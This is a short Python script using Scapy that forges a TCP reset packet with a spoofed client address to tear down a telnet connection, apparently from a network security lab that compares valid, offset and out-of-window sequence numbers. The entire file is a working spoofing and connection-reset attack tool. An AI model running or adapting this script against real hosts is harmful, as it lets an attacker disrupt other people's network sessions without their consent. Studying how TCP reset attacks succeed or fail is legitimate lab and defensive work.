#!/usr/bin/env python3

from scapy.all import *

CLIENT_IP = "10.9.0.6"
SERVER_IP = "10.9.0.7"
CLIENT_PORT = int(input("Client port: "))
SERVER_PORT = 23

# Enter the expected next sequence number for the client.
expected_seq = int(input("Expected client sequence number: "))

print("\nChoose experiment:")
print("1 - Valid sequence number")
print("2 - Sequence number + 400")
print("3 - Sequence number outside the window")

choice = input("Choice: ")

if choice == "1":
    rst_seq = expected_seq
elif choice == "2":
    rst_seq = expected_seq + 400
elif choice == "3":
    rst_seq = expected_seq + 100000000
else:
    raise SystemExit("Invalid choice")

ip = IP(src=CLIENT_IP, dst=SERVER_IP)

tcp = TCP(
    sport=CLIENT_PORT,
    dport=SERVER_PORT,
    flags="R",
    seq=rst_seq
)

pkt = ip / tcp

print("\nSending TCP RST:")
print(f"Source: {CLIENT_IP}:{CLIENT_PORT}")
print(f"Destination: {SERVER_IP}:{SERVER_PORT}")
print(f"Sequence number: {rst_seq}")
print(f"Experiment: {choice}")

send(pkt, verbose=0)

print("RST sent.")